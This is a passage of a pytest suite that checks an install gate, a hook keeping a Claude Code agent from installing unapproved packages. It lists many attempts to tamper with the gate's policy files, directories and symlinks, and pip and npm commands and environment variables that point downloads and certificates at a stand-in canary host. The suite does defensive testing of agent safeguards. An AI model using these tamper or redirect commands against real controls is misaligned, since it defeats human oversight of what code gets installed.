    script = (f"for p in {fx.POLICY_DIR} /opt/bp/guards; do stat -c '%n %u:%g:%a %F' $p; done; "
              f"for f in {' '.join(shipped)}; do stat -c '%n %u:%g:%a %F %h' {fx.POLICY_DIR}/$f; "
              f"done; stat -c '%n %u:%g:%a %F %h' {fx.GUARD_FILE} {WEB_APPROVAL}; "
              f"sha256sum {fx.GUARD_FILE} {SEED_GUARD} {WEB_APPROVAL} {SEED_WEB_APPROVAL}")
    proc = run_image(image, BP, script, groups=BP_GROUPS)
    assert proc.returncode == 0, proc.stderr
    lines = proc.stdout.splitlines()
    assert f"{fx.POLICY_DIR} 0:0:755 directory" in lines, lines
    for name in shipped:
        # stat's %F says "regular empty file" for size 0, and an empty allow or lock is valid
        # (the interface; step 3 item 6).
        assert {f"{fx.POLICY_DIR}/{name} 0:0:644 regular file 1",
                f"{fx.POLICY_DIR}/{name} 0:0:644 regular empty file 1"} & set(lines), (name, lines)
    assert f"{fx.GUARD_FILE} 0:0:644 regular file 1" in lines, lines
    assert f"{WEB_APPROVAL} 0:0:644 regular file 1" in lines, lines
    sums = dict(reversed(line.split()) for line in lines if line.count(" ") == 2
                and len(line.split()[0]) == 64)
    assert sums[fx.GUARD_FILE] == sums[SEED_GUARD], sums
    assert sums[WEB_APPROVAL] == sums[SEED_WEB_APPROVAL], sums
    if STAGED_GUARD.is_file():
        assert sums[fx.GUARD_FILE] == hashlib.sha256(STAGED_GUARD.read_bytes()).hexdigest()
        staged_web = STAGED_GUARD.parent / "web_approval.py"
        assert sums[WEB_APPROVAL] == hashlib.sha256(staged_web.read_bytes()).hexdigest()
    for name in shipped:
        proc = run_image(image, BP, f"cat {fx.POLICY_DIR}/{name}")
        assert proc.stdout == (SHIPPED_POLICY / name).read_text(), name
        assert fx.POLICY_MARKER not in proc.stdout, name
    if "config" in shipped:
        config = {k: v for k, _, v in (line.partition("=") for line in
                  (SHIPPED_POLICY / "config").read_text().splitlines()
                  if line.strip() and not line.startswith("#"))}
        assert config.get("PROXY") == fx.PROXY, config
        assert not {"CA_FILE", "PYPI_URL", "NPM_URL"} & set(config), config
        assert int(config.get("COOLDOWN_DAYS", fx.COOLDOWN_DAYS)) >= fx.COOLDOWN_DAYS, config
    for command, want in (("ls -la /work", None), (pip("bpfix-locked==1.0.0"), "refused")):
        proc = run_image(image, BP, MANAGED_COMMAND, stdin=fx.hook_input(command),
                         groups=BP_GROUPS)
        verdict = fx.parse_verdict(proc.returncode, proc.stdout, proc.stderr)
        if want is None:
            assert_passes(verdict, command)
        else:
            assert_refused(verdict, command)
            assert verdict.decision == "deny", verdict
            assert UNAVAILABLE.search(gate_reason(verdict)), verdict
    # The test stack reads the fixture's policy, not the shipped one.
    proc = gate.exec(WORKSPACE, ["/bin/sh", "-c", f"grep -c ' {fx.POLICY_DIR} ' "
                                                  "/proc/self/mountinfo; head -n 1 "
                                                  f"{fx.POLICY_DIR}/allow; cat "
                                                  "/data/claude/settings.json 2>/dev/null; true"],
                     user=BP)
    assert proc.returncode == 0, proc.stderr
    count, marker, settings = (proc.stdout.split("\n", 2) + ["", ""])[:3]
    assert count.strip() == "1" and marker == fx.POLICY_MARKER, proc.stdout
    assert fx.GUARD_NAME not in settings and "install_gate" not in settings, settings
    assert_sent(ask(gate, pip(f"{fx.MISSING}==1.0.0")), "missing, in the stack")


@pytest.mark.live
@pytest.mark.signin
def test_dispatch_refuses_unverified_install(gate):
    """Revision 9, open call 2: the install of a package that does not exist, driven through
    Claude Code's real pre-execution hook dispatch, is refused and installs nothing. The
    real Claude Code comes from one run of the claude-install one-shot (the internet: live).
    As bp, with no sign-in, `claude -p` is asked to run the install with its Bash tool.

    PreToolUse fires only on a tool call a model asks for (S0 facts, claim 10), so if the
    pinned version needs a sign-in before any turn, this test fails with that finding and
    never skips: open call 2 is then option (b), and Task 4.6's signed-in smoke test must
    drive this install (a row in docs/release-checklist.md, which Task 9.1 enforces)."""
    run = gate.run("claude-install", [], timeout_s=1800, aliases=True)
    assert run.returncode == 0, run.stdout[-2000:] + run.stderr[-2000:]
    command = pip(f"{fx.MISSING}==1.0.0")
    log_before, fix_before = len(gate_log(gate)), len(fixture_events(gate))
    before = snapshot(gate)
    prompt = ("Use the Bash tool to run exactly this one command, and nothing else: "
              f"{command}")
    proc = gate.exec(WORKSPACE, ["/bin/sh", "-c", f"cd /work && claude -p {shlex.quote(prompt)} "
                                                  "</dev/null"], user=BP, timeout_s=600)
    said = (proc.stdout + proc.stderr)[-3000:]
    lines = gate_log(gate)[log_before:]
    # The release logs the miss as the approver's request (event approval-requested, or
    # registry-miss with no usable approver), its reason the interface's registry-miss reason;
    # as the approver's request, followed by that request, whose id is the line's own `request`
    # field (governance--v0.3.12; the deny Claude Code saw is not read here).
    miss = fx.registry_miss("pypi", fx.MISSING, "1.0.0")["reason"]
    misses = [line for line in lines if line.get("name") == fx.MISSING
              and ((line["event"] == "approval-requested"
                    and line["reason"].startswith(f"{miss} (request {line.get('request')})"))
                   or (line["event"] == "registry-miss" and line["reason"].startswith(miss)))]
    assert misses, ("Claude Code's dispatch did not reach the install gate. If it asked for a "
                    "sign-in first, open call 2 is option (b): the row is Task 4.6's, "
                    f"docs/release-checklist.md row 4.1. Claude Code said: {said}")
    asked = requests(fixture_events(gate)[fix_before:])
    assert ("pypi.org", "GET", f"/pypi/{fx.MISSING}/1.0.0/json", 404) in asked, asked
    after = snapshot(gate)
    assert after["packages"] == before["packages"], (before["packages"], after["packages"])
    changed = {p for p in set(before["files"]) | set(after["files"])
               if before["files"].get(p) != after["files"].get(p)}
    # Claude Code writes its own state under /data/claude and its caches under HOME; nothing
    # of a package may appear anywhere.
    assert not [p for p in changed if p.startswith("/work/") or fx.MISSING.replace("-", "_") in p
                or fx.MISSING in p], sorted(changed)


# --- the policy is out of bp's reach (open call 6, after review round 1) -------------------------

FAKE_ALLOW = "pypi:bpfix-unlisted\nnpm:bpfix-unlisted\n"
FAKE_LOCK = "pypi:bpfix-unlisted==1.0.0\nnpm:bpfix-unlisted@1.0.0\n"
FAKE_CONFIG = (f"PYPI_URL={fx.CANARY_URL}\nNPM_URL={fx.CANARY_URL}\nPROXY={fx.PROXY}\n"
               "COOLDOWN_DAYS=14\nLOG=/tmp/fake-gate/log\n")
# Files bp makes in its own /tmp: a whole permissive policy, a parent for it, and one file to
# rename or link over a policy file.
FAKE_SETUP = ("mkdir -p /tmp/fake-gate /tmp/fake-parent/install-gate && "
              f"printf '%s' {shlex.quote(FAKE_ALLOW)} > /tmp/fake-gate/allow && "
              f"printf '%s' {shlex.quote(FAKE_LOCK)} > /tmp/fake-gate/lock && "
              f"printf '%s' {shlex.quote(FAKE_CONFIG)} > /tmp/fake-gate/config && "
              "cp /tmp/fake-gate/* /tmp/fake-parent/install-gate/ && "
              f"printf '%s' {shlex.quote(FAKE_LOCK)} > /tmp/evil-file && "
              "printf 'def main():\\n    pass\\n' > /tmp/fake-gate/install_gate_guard.py")


def policy_files(in_stack: bool) -> list[str]:
    names = ("allow", "lock", "config") if in_stack else sorted(
        p.name for p in SHIPPED_POLICY.iterdir())
    return [f"{fx.POLICY_DIR}/{n}" for n in names]


def guarded_files(in_stack: bool) -> list[str]:
    out = [*policy_files(in_stack), fx.GUARD_FILE, LAUNCHER, MANAGED_PATH]
    return out + [fx.CA_FILE] if in_stack else out


def write_attempts(files: list[str]) -> list[str]:
    out = []
    for f in files:
        out += [f"printf '%s' {shlex.quote(FAKE_LOCK)} >> {f}", f": > {f}", f"chmod 0666 {f}",
                f"touch {f}", f"/usr/bin/python3 -I -c \"open('{f}', 'r+b').write(b'#')\"",
                f"/usr/bin/python3 -I -c \"import os; os.truncate('{f}', 0)\""]
    return out


def rename_attempts(files: list[str]) -> list[str]:
    out = []
    for f in files:
        out += [f"cp {f} /tmp/r && printf '%s' {shlex.quote(FAKE_LOCK)} >> /tmp/r && mv -f /tmp/r {f}",
                f"mv -f /tmp/evil-file {f}",
                f"/usr/bin/python3 -I -c \"import os; os.replace('/tmp/evil-file', '{f}')\"",
                f"/usr/bin/python3 -I -c \"import os; os.rename('/tmp/evil-file', '{f}')\"",
                f"mv -f {f} {f}.old", f"ln -f /tmp/evil-file {f}"]
    return out


PARENTS = (fx.POLICY_DIR, "/opt/bp/etc", "/opt/bp", "/opt", "/opt/bp/guards", "/opt/bp/libexec",
           "/etc/claude-code", "/etc", "/usr/local", "/usr")


def parent_attempts(in_stack: bool) -> list[str]:
    dirs = PARENTS + ((fx.CA_DIR,) if in_stack else ())
    out = []
    for d in dirs:
        out += [f"mv {d} {d}.old", f"rmdir {d}", f"chmod 0777 {d}", f"mkdir {d}/bp-new",
                f"/usr/bin/python3 -I -c \"import os; os.rename('/tmp/fake-gate', '{d}')\"",
                f"/usr/bin/python3 -I -c \"import os; os.replace('/tmp/fake-gate', '{d}')\""]
    for d in (fx.POLICY_DIR, "/opt/bp/guards", "/etc/claude-code"):
        out.append(f"rm -rf {d}")
    # The gate's first policy directory: making it would replace the shipped policy.
    out += [f"mkdir -p {fx.PRIORITY_POLICY_DIR}", "mkdir /usr/local/governance-lib",
            f"cp -r /tmp/fake-gate {fx.PRIORITY_POLICY_DIR}",
            "cp -r /tmp/fake-parent /usr/local/governance-lib",
            f"/usr/bin/python3 -I -c \"import os; os.rename('/tmp/fake-gate', "
            f"'{fx.PRIORITY_POLICY_DIR}')\"",
            "/usr/bin/python3 -I -c \"import os; os.rename('/tmp/fake-parent', "
            "'/usr/local/governance-lib')\""]
    return out


def symlink_attempts(files: list[str]) -> list[str]:
    out = [f"ln -s /tmp/fake-gate {fx.PRIORITY_POLICY_DIR}",
           "ln -s /tmp/fake-parent /usr/local/governance-lib",
           f"ln -sfn /tmp/fake-gate {fx.POLICY_DIR}",
           f"ln -s /tmp/fake-gate {fx.POLICY_DIR}/fake",
           f"ln -sf /tmp/fake-gate/install_gate_guard.py {fx.GUARD_FILE}",
           "ln -s /tmp/fake-gate /opt/bp/etc/install-gate.d"]
    for f in files:
        out.append(f"ln -sf /tmp/fake-gate/{f.rsplit('/', 1)[1]} {f}")
    return out


def bp_own_links() -> str:
    """Links bp CAN make, in the places it owns, each named like the gate's policy and
    pointing at the permissive one: none of them may change what the gate reads."""
    targets = ["/tmp/install-gate", "/work/.install-gate", "/work/install-gate",
               "/home/bp/.install-gate", "/home/bp/.config/install-gate",
               "/data/claude/install-gate", "/tmp/governance-lib"]
    return " && ".join(["mkdir -p /home/bp/.config"]
                       + [f"ln -sfn /tmp/fake-gate {t}" for t in targets])


def snapshot_script(files: list[str], dirs: tuple[str, ...]) -> str:
    return (f"sha256sum {' '.join(files)}; stat -c '%n %u:%g:%a %h' {' '.join(files)} "
            f"{' '.join(dirs)}; for d in {' '.join(dirs)}; do echo \"$d:\"; ls -A $d; done; "
            f"ls -ld {fx.PRIORITY_POLICY_DIR} /usr/local/governance-lib 2>&1; true")


def tamper_script(attempts: list[str], files: list[str], dirs: tuple[str, ...]) -> str:
    loop = "; ".join(f"sh -c {shlex.quote(a)} 2>/dev/null && echo {shlex.quote('allowed: ' + a)}"
                     for a in attempts)
    snap = snapshot_script(files, dirs)
    return f"{FAKE_SETUP} || exit 3; {snap}; echo ---; {loop}; echo ---; {snap}"


DECOY_DIR = "/tmp/decoy"


def decoy_control(image: str, make_attempts, files: list[str], user: str, groups: tuple) -> None:
    """The positive control of a tamper loop: the same attempts, made by MAKE_ATTEMPTS for
    copies of FILES that USER owns in its own /tmp, each succeed. So a refusal in the loop is
    the owner's and the mode's doing, not a tool the image lacks or a quoting fault. Each
    attempt gets fresh copies (and a fresh /tmp/evil-file), since a rename uses its source up."""
    decoys = [f"{DECOY_DIR}/{f.rsplit('/', 1)[1]}" for f in files]
    assert len(set(decoys)) == len(decoys), decoys
    attempts = make_attempts(decoys)
    reset = (f"rm -rf {DECOY_DIR} /tmp/r && mkdir {DECOY_DIR} && "
             + " && ".join(f"printf 'decoy\\n' > {d}" for d in decoys)
             + f" && printf '%s' {shlex.quote(FAKE_LOCK)} > /tmp/evil-file")
    loop = "; ".join(f"{{ {reset}; }} || exit 3; sh -c {shlex.quote(a)} 2>/dev/null "
                     f"&& echo ok || echo {shlex.quote('FAILED: ' + a)}" for a in attempts)
    proc = run_image(image, user, loop, groups=groups, timeout=600)
    assert proc.returncode == 0, (user, proc.stdout[-2000:], proc.stderr[-2000:])
    lines = proc.stdout.splitlines()
    assert lines == ["ok"] * len(attempts), (user, [ln for ln in lines if ln != "ok"])


def tamper_in_image(image: str, attempts: list[str], user: str = BP, control=None) -> None:
    """ATTEMPTS as USER in a throwaway container of the shipped image with a WRITABLE root
    filesystem, so only owners and modes refuse them: none succeeds, and every guarded file,
    directory and listing is as before. CONTROL, when given, is the function that made
    ATTEMPTS from the guarded files: decoy_control runs it on copies USER owns first."""
    groups = BP_GROUPS if user == BP else ()
    files = guarded_files(False)
    if control is not None:
        decoy_control(image, control, files, user, groups)
    script = tamper_script(attempts, files, PARENTS)
    proc = run_image(image, user, script, read_only=False, groups=groups, timeout=600)
    assert proc.returncode == 0, (user, proc.stdout[-2000:], proc.stderr[-2000:])
    before, tried, after = proc.stdout.split("---\n")
    assert "allowed:" not in tried, (user, tried)
    assert before == after, (user, before, after)


def tamper_in_stack(gate: Stack, attempts: list[str], extra_setup: str = "") -> None:
    """ATTEMPTS as bp in the running workspace (read-only root, the fixture policy on a
    read-only mount): none succeeds and nothing guarded changes; then the gate still refuses
    bpfix-unlisted, which every attempt tried to let through (the exact pip form after its
    lookup, for not being on the fixture's lists; npm's form and the bare name as forms the
    release never passes), and still passes bpfix-locked, so it still reads the fixture's
    policy; and nothing reached the canary the fake policy names."""
    files = guarded_files(True)
    script = tamper_script(attempts, files, PARENTS + (fx.CA_DIR,))
    if extra_setup:
        script = f"{extra_setup} || exit 4; {script}"
    canary_before = len(fixture_events(gate, "index-canary"))
    proc = gate.exec(WORKSPACE, ["/bin/sh", "-c", script], user=BP, timeout_s=600)
    assert proc.returncode == 0, (proc.stdout[-2000:], proc.stderr[-2000:])
    before, tried, after = proc.stdout.split("---\n")
    assert "allowed:" not in tried, tried
    assert before == after, (before, after)
    seeded = fx.fixture_policy()
    for name, data in seeded.items():
        assert f"{hashlib.sha256(data).hexdigest()}  {fx.POLICY_DIR}/{name}" in before, name
    verdict = ask(gate, pip("bpfix-unlisted==1.0.0"))
    assert_sent(verdict, "bpfix-unlisted")
    assert gate_reason(verdict).startswith(
        "pypi:bpfix-unlisted==1.0.0 is neither in the gate's lock nor on its allow-list"), verdict
    for command in (npm("bpfix-unlisted@1.0.0"), pip("bpfix-unlisted")):
        assert_sent(ask(gate, command), command)
    assert_passes(ask(gate, pip("bpfix-locked==1.0.0")), "the fixture policy still reads")
    canary = fixture_events(gate, "index-canary")[canary_before:]
    assert not [e for e in canary if e.get("event") == "connection"], canary
    gate.exec(WORKSPACE, ["/bin/sh", "-c", "rm -rf /tmp/fake-gate /tmp/fake-parent /tmp/evil-file "
                                           "/tmp/r"], user=BP)


@pytest.mark.parametrize("user", IMAGE_USERS)
def test_install_policy_not_writable_by_bp(image, gate, user):
    """Writing to the allow-list, the lock, the gate's config, its guard copy, the launcher or
    the managed file fails for every image user (bp with its terminal groups first), on a
    writable root; then, in the stack, bp's same writes fail and the install of a package
    they tried to add is still refused."""
    tamper_in_image(image, write_attempts(guarded_files(False)), user, control=write_attempts)
    if user == BP:
        tamper_in_stack(gate, write_attempts(guarded_files(True)))


def test_install_policy_not_replaceable_by_rename(image, gate):
    """Renaming a file of bp's over any of them, or renaming one away, fails (rename(2) on
    the same filesystem in the throwaway container, whose /tmp is on the root), and the
    install is still refused."""
    tamper_in_image(image, rename_attempts(guarded_files(False)), control=rename_attempts)
    tamper_in_stack(gate, rename_attempts(guarded_files(True)))


def test_install_policy_parent_dir_not_replaceable(image, gate):
    """Removing, renaming, opening up or replacing any parent directory of them fails, up to
    /usr and /etc, and so does making the gate's first policy directory,
    /usr/local/governance-lib/install-gate, which would replace the shipped policy outright;
    the install is still refused."""
    tamper_in_image(image, parent_attempts(False))
    tamper_in_stack(gate, parent_attempts(True))


def test_install_policy_not_redirected_by_symlink(image, gate):
    """No symbolic link bp can create changes what the gate reads: a link over a policy file,
    the guard, the policy directory or the first policy directory is refused; and links bp
    can make in what it owns (/tmp, /work, /home/bp, /data/claude), each named like the
    policy and pointing at a permissive one, change nothing: the install is still refused."""
    tamper_in_image(image, symlink_attempts(guarded_files(False)))
    tamper_in_stack(gate, symlink_attempts(guarded_files(True)),
                    extra_setup=f"{FAKE_SETUP} && {bp_own_links()}")
    gate.exec(WORKSPACE, ["/bin/sh", "-c", "rm -f /tmp/install-gate /work/.install-gate "
                                           "/work/install-gate /home/bp/.install-gate "
                                           "/home/bp/.config/install-gate "
                                           "/data/claude/install-gate /tmp/governance-lib"],
              user=BP)


PROJECT_LOCKS = {
    "requirements.txt": "bpfix-unlisted==1.0.0\n",
    "requirements.lock": "bpfix-unlisted==1.0.0\n",
    "constraints.txt": "bpfix-unlisted==1.0.0\n",
    "pylock.toml": "[[packages]]\nname = \"bpfix-unlisted\"\nversion = \"1.0.0\"\n",
    "poetry.lock": "[[package]]\nname = \"bpfix-unlisted\"\nversion = \"1.0.0\"\n",
    "uv.lock": "[[package]]\nname = \"bpfix-unlisted\"\nversion = \"1.0.0\"\n",
    "Pipfile.lock": json.dumps({"default": {"bpfix-unlisted": {"version": "==1.0.0"}}}),
    "package.json": json.dumps({"name": "p", "version": "1.0.0",
                                "dependencies": {"bpfix-unlisted": "1.0.0"}}),
    "package-lock.json": json.dumps({"name": "p", "lockfileVersion": 3, "packages": {
        "node_modules/bpfix-unlisted": {"version": "1.0.0"}}}),
    "npm-shrinkwrap.json": json.dumps({"name": "p", "lockfileVersion": 3, "packages": {
        "node_modules/bpfix-unlisted": {"version": "1.0.0"}}}),
    "yarn.lock": "bpfix-unlisted@1.0.0:\n  version \"1.0.0\"\n",
    "pnpm-lock.yaml": "packages:\n  bpfix-unlisted@1.0.0: {}\n",
    "allow": FAKE_ALLOW, "lock": FAKE_LOCK,
    ".install-gate/allow": FAKE_ALLOW, ".install-gate/lock": FAKE_LOCK,
    ".bp/install-gate/allow": FAKE_ALLOW, ".bp/install-gate/lock": FAKE_LOCK,
}


def test_agent_edit_of_project_lock_does_not_pass(gate):
    """Open call 6 (i), option a: only the image's lock and allow-list count. bp (the agent)
    writes bpfix-unlisted into every lock and list form a project could carry, in /work and in
    a project directory the hook input names as its cwd: the install stays refused, by exact
    form, through -r and -c, and as a bare `npm install` or `npm ci` that would read them.
    The control: once the image-side lock (the fixture's, written as root) carries it, the
    exact pip form passes, so its refusal was the lock's doing; npm's form stays refused (the
    release passes no npm install on its own, locked or not)."""
    project = "/work/bpfix-project"
    writer = ("import json, os, sys\n"
              "files = json.loads(sys.stdin.read())\n"
              "for root in sys.argv[1:]:\n"
              "    for name, text in files.items():\n"
              "        path = os.path.join(root, name)\n"
              "        os.makedirs(os.path.dirname(path), exist_ok=True)\n"
              "        open(path, 'w').write(text)\n")
    proc = gate.exec(WORKSPACE, ["/usr/bin/python3", "-I", "-c", writer, "/work", project],
                     user=BP, stdin=json.dumps(PROJECT_LOCKS))
    assert proc.returncode == 0, proc.stderr
    try:
        for cwd in ("/work", project):
            for command in (pip("bpfix-unlisted==1.0.0"), npm("bpfix-unlisted@1.0.0"),
                            pip("bpfix-unlisted"), npm("bpfix-unlisted"),
                            f"pip install --no-deps --only-binary=:all: -r {cwd}/requirements.txt",
                            f"pip install --no-deps --only-binary=:all: -c {cwd}/constraints.txt "
                            "bpfix-unlisted==1.0.0",
                            "npm install", f"npm install --before={before_date()}", "npm ci",
                            f"cd {cwd} && npm install --before={before_date()}"):
                assert_sent(ask(gate, command, cwd=cwd), (cwd, command))
        lock = (*fx.LOCK, "pypi:bpfix-unlisted==1.0.0", "npm:bpfix-unlisted@1.0.0")
        seed(gate, fx.POLICY_VOLUME, fx.fixture_policy(lock=lock))
        assert_passes(ask(gate, pip("bpfix-unlisted==1.0.0"), cwd=project), "control")
        assert_sent(ask(gate, npm("bpfix-unlisted@1.0.0"), cwd=project), "npm, locked")
    finally:
        seed(gate, fx.POLICY_VOLUME, fx.fixture_policy())
        gate.exec(WORKSPACE, ["/bin/sh", "-c", f"rm -rf {project} /work/.install-gate /work/.bp "
                  + " ".join(f"/work/{n}" for n in PROJECT_LOCKS if "/" not in n)], user=BP)


# --- unverifiable means refused ---------------------------------------------------------------

UNVERIFIABLE = ("registry-unreachable", "registry-without-date", "lock-unreadable",
                "allow-unreadable", "interpreter-missing")
# The places an install or bp can change, and Python's packages, without Python: every entry
# that is not a directory, and each regular file's SHA-256. Python's site directory is found
# from its standard library (/usr/lib/python3.X/os.py), not named, and no standard library is a
# failure (exit 5), so a new Python version cannot make the packages half check nothing. The
# site directory need not exist (measured 2026-11-18 on the :lane4 image: site.getsitepackages()
# is /usr/lib/python3.14/site-packages, which is absent); an absent root is printed as such, so
# an install that creates it changes the snapshot.
SHELL_SNAPSHOT = ("set --; for lib in /usr/lib/python3.*/os.py; do [ -f \"$lib\" ] && "
                  "set -- \"$@\" \"${lib%/os.py}/site-packages\"; done; [ $# -gt 0 ] || "
                  "{ echo 'no Python standard library under /usr/lib/python3.*' >&2; exit 5; }; "
                  "for r in /work /home/bp /data/claude /tmp \"$@\"; "
                  "do [ -e \"$r\" ] || { echo \"absent: $r\"; continue; }; "
                  "find \"$r\" -xdev ! -type d | sort; "
                  "find \"$r\" -xdev -type f -exec sha256sum {} \\; | sort; done")


@pytest.mark.parametrize("case", UNVERIFIABLE)
def test_unverifiable_install_installs_nothing(image, gate, case):
    """With, in turn, the registry unreachable (its container stopped), the registry answering
    without a publication date (bpfix-undated, on the lock), the lock unreadable to bp (root
    0600), the allow-list unreadable (root 0600) and the hook's interpreter missing, an
    install that would otherwise pass is refused, and the installed packages and every file
    bp can change are unchanged. For each case but the interpreter's, the control first: the
    same install passes in the same stack before the fault. A missing interpreter means the
    hook cannot start (exit 127 from /usr/bin/env): that is not a verdict, and only the
    managed "onFailure": "block" makes Claude Code refuse it (Task 4.6 row G5 for dispatch),
    so the test checks the exit and that the entry blocks on failure. The install is the exact
    pip form, the one the release lets pass on its own (step 2 also asked npm's form, which the
    release never passes, so it has no control here; the interpreter's case still asks both);
    each refusal is the gate's deny, sent to the approver, with the fault as its reason where
    the release words it plainly."""
    commands = [pip("bpfix-locked==1.0.0")]
    if case == "interpreter-missing":
        commands = [pip("bpfix-locked==1.0.0"), npm("bpfix-locked@1.0.0")]
        found = gate_in_image(image)
        assert found["entries"][0]["hooks"][0]["onFailure"] == "block", found
        # A throwaway container of the shipped image (root filesystem writable, no network),
        # whose interpreter root removes; the hook is then asked as bp. The snapshot is a
        # shell one here, since Python is what is gone.
        name = f"{LABEL}-{uuid.uuid4().hex[:12]}"
        started = docker("run", "-d", "--name", name, "--label", LABEL, "--pull", "never",
                         "--network", "none", "--cap-drop", "ALL", "--security-opt",
                         "no-new-privileges:true", "--user", "0:0", "--entrypoint", "/bin/sh",
                         image, "-c", "sleep 600")
        assert started.returncode == 0, started.stderr
        try:
            before = docker("exec", "-u", BP, name, "/bin/sh", "-c", SHELL_SNAPSHOT)
            assert before.returncode == 0, before.stderr
            gone = docker("exec", "-u", "0:0", name, "/bin/sh", "-c",
                          "rm -f /usr/bin/python3 /usr/bin/python3.14 && "
                          "! test -e /usr/bin/python3")
            assert gone.returncode == 0, gone.stderr
            for command in commands:
                proc = docker("exec", "-i", "-u", BP, name, "/bin/sh", "-c", MANAGED_COMMAND,
                              input=fx.hook_input(command))
                assert proc.returncode not in (0, 2) and not proc.stdout.strip(), (command, proc)
            after = docker("exec", "-u", BP, name, "/bin/sh", "-c", SHELL_SNAPSHOT)
            assert after.returncode == 0, after.stderr
            assert after.stdout == before.stdout, (before.stdout, after.stdout)
        finally:
            docker("rm", "-f", name)
        return
    # The control: the dated bpfix-locked passes in this stack before the fault (for
    # registry-without-date, before bpfix-undated is asked).
    for command in commands:
        assert_passes(ask(gate, command), ("control", case, command))
    if case == "registry-without-date":
        commands = [pip("bpfix-undated==1.0.0")]
    # Every case names its own cause, so a deny for another reason (the lock, the allow-list)
    # fails the test. registry-unreachable: the release's three ways of not reaching the
    # registry (_fetch at governance--v0.3.8): the error through the proxy, the proxy's own
    # 5xx answer for the stopped fixture, or the budget spent waiting.
    because: str | tuple[str, ...] = {
        "registry-without-date": "the registry gave no publication date for "
                                 "pypi:bpfix-undated==1.0.0",
        "registry-unreachable": ("the registry is unreachable (", "the registry answered HTTP 5",
                                 "the registry could not be asked in time"),
        "lock-unreadable": f"install-gate policy refused: cannot open {fx.POLICY_DIR}/lock ",
        "allow-unreadable": f"install-gate policy refused: cannot open {fx.POLICY_DIR}/allow ",
    }[case]
    no_policy = case in ("lock-unreadable", "allow-unreadable")
    before = snapshot(gate, no_policy=no_policy)
    try:
        if case == "registry-unreachable":
            gate.compose("stop", "registry-fixture", check=True)
        elif case == "lock-unreadable":
            seed(gate, fx.POLICY_VOLUME, fx.fixture_policy(), {"lock": 0o600})
        elif case == "allow-unreadable":
            seed(gate, fx.POLICY_VOLUME, fx.fixture_policy(), {"allow": 0o600})
        for command in commands:
            verdict = ask(gate, command)
            assert_sent(verdict, (case, command))
            assert gate_reason(verdict).startswith(because), (case, verdict)
    finally:
        seed(gate, fx.POLICY_VOLUME, fx.fixture_policy())
        ensure_registry(gate)
    assert snapshot(gate, no_policy=no_policy) == before, case


# --- the spec's additions -----------------------------------------------------------------------

# Everything a caller could set to move the lookups elsewhere: the managers' own index and
# registry variables, every proxy variable, CA variables, and the gate's own config keys as
# variables. The registered command clears them before Python starts; the gate itself must read
# none either (the interface), which ask_guard_directly checks.
HOSTILE_ENV = {
    "PIP_INDEX_URL": f"{fx.CANARY_URL}/simple", "PIP_EXTRA_INDEX_URL": f"{fx.CANARY_URL}/simple",
    "PIP_TRUSTED_HOST": fx.CANARY_HOST, "PIP_PROXY": f"http://{fx.CANARY_HOST}:443",
    "PIP_CONFIG_FILE": "/tmp/evil-pip.conf",
    "npm_config_registry": f"{fx.CANARY_URL}/", "NPM_CONFIG_REGISTRY": f"{fx.CANARY_URL}/",
    "npm_config_proxy": f"http://{fx.CANARY_HOST}:443",
    "npm_config_https_proxy": f"http://{fx.CANARY_HOST}:443",
    "HTTPS_PROXY": f"http://{fx.CANARY_HOST}:443", "https_proxy": f"http://{fx.CANARY_HOST}:443",
    "HTTP_PROXY": f"http://{fx.CANARY_HOST}:443", "http_proxy": f"http://{fx.CANARY_HOST}:443",
    "ALL_PROXY": f"http://{fx.CANARY_HOST}:443", "all_proxy": f"http://{fx.CANARY_HOST}:443",
    "NO_PROXY": "*", "no_proxy": "*",
    "SSL_CERT_FILE": "/tmp/evil-ca.pem", "SSL_CERT_DIR": "/tmp", "REQUESTS_CA_BUNDLE":
    "/tmp/evil-ca.pem", "NODE_EXTRA_CA_CERTS": "/tmp/evil-ca.pem", "PYTHONHTTPSVERIFY": "0",
    "PYPI_URL": fx.CANARY_URL, "NPM_URL": fx.CANARY_URL, "PROXY": f"http://{fx.CANARY_HOST}:443",
    "CA_FILE": "/tmp/evil-ca.pem", "COOLDOWN_DAYS": "0", "LOG": "/tmp/evil-gate.log",
    "PYTHONPATH": "/tmp/evil", "PATH": "/tmp/evil:/usr/bin:/bin",
}
_C = fx.CANARY_URL
ON_THE_COMMAND = (
    f"PIP_INDEX_URL={_C}/simple " + pip("bpfix-locked==1.0.0"),
    f"PIP_EXTRA_INDEX_URL={_C}/simple " + pip("bpfix-locked==1.0.0"),
    f"pip install --index-url {_C}/simple --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install --index-url={_C}/simple --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install -i {_C}/simple --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install --extra-index-url {_C}/simple --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install --find-links {_C}/ --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install -f {_C}/ --no-deps --only-binary=:all: bpfix-locked==1.0.0",
    f"pip install --proxy http://{fx.CANARY_HOST}:443 --no-deps --only-binary=:all: "
    "bpfix-locked==1.0.0",
    f"pip install --trusted-host {fx.CANARY_HOST} --no-deps --only-binary=:all: "
    "bpfix-locked==1.0.0",
    f"pip install --no-deps --only-binary=:all: {_C}/bpfix_locked-1.0.0-py3-none-any.whl",
    f"npm_config_registry={_C}/ " + npm("bpfix-locked@1.0.0"),
    f"NPM_CONFIG_REGISTRY={_C}/ " + npm("bpfix-locked@1.0.0"),
    f"npm install --registry={_C}/ --before={before_date()} bpfix-locked@1.0.0",
    f"npm install --registry {_C}/ --before={before_date()} bpfix-locked@1.0.0",
    f"npm install --@bpfix:registry={_C}/ --before={before_date()} @bpfix/scoped@1.0.0",
    f"npm install --proxy=http://{fx.CANARY_HOST}:443 --before={before_date()} bpfix-locked@1.0.0",
    f"npm install --https-proxy=http://{fx.CANARY_HOST}:443 --before={before_date()} "
    "bpfix-locked@1.0.0",
    f"npm install --before={before_date()} {_C}/bpfix-locked-1.0.0.tgz",
)

CONNECT_PROBE = r"""
import json, socket, sys
s = socket.create_connection(("egress", 8180), timeout=10)
s.settimeout(10)
target = sys.argv[1]
s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (target, target)).encode())
data = b""
while b"\r\n\r\n" not in data:
    chunk = s.recv(4096)
    if not chunk:
        break
    data += chunk
first = data.split(b"\r\n", 1)[0].split(b" ")
print(json.dumps({"status": int(first[1]) if len(first) > 1 and first[1].isdigit() else 0}))
"""


def test_install_gate_destination_is_constant(gate):
